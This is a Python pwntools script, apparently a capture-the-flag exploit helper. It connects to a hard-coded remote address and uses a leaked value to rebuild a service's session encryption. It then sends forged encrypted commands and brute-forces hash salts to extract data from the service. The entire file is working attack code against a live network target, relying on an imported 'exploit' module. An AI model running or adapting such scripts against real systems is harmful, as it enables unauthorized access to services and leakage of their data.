#!/usr/bin/env python3
import sys
from pwn import *
from exploit import Session, recv_leak, hash32, derive_globals, CMD_PRINT


def main(target='47.128.14.16:1342'):
    host, port = target.split(':')
    p = remote(host, int(port))
    leak16 = recv_leak(p)
    sess = Session(leak16)

    def send_cmd_raw(cmd, payload=b''):
        hdr = sess.cmd_header(cmd, 0)
        enc = sess.encrypt(payload)
        sess.next()
        p.send(hdr + enc)
        try:
            data = p.recv(timeout=0.5)
        except Exception:
            data = b''
        if data:
            sess.count -= 1
            ks = sess.stream(len(data))
            sess.count += 1
            return bytes(a ^ b for a, b in zip(data, ks))
        return b''

    g = derive_globals(leak16)
    print('testing globals...')
    out = send_cmd_raw(CMD_PRINT, g)
    print('globals ->', out)

    print('testing hash32 salts...')
    for salt in range(0x40000000, 0x40000020):
        payload = hash32(g, salt)
        out = send_cmd_raw(CMD_PRINT, payload)
        if out and len(out) > 8:
            print(hex(salt), out)
            break
        if salt % 8 == 0:
            print('.', end='', flush=True)
    p.close()

if __name__ == '__main__':
    main(sys.argv[1] if len(sys.argv)>1 else '47.128.14.16:1342')
